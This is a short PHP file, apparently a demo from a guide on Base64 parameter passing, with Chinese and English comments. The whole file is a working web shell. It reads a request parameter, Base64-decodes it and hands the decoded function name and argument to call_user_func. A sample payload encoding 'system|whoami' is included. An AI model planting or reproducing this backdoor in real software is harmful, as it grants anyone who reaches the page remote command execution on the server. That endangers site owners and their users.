<?php
// Demo for Guide 9.1 Base64 Parameter Passing | 手册 9.1 Base64传参
// 传参内容: a=c3lzdGVtfHdob2FtaSAg（即 system|whoami 的Base64加密）
// 用法 Usage: GET/POST a=<base64(func|arg)>
$decrpt = $_REQUEST['a'];
$arrs = explode("|", base64_decode($decrpt));
call_user_func($arrs[0],$arrs[1]);
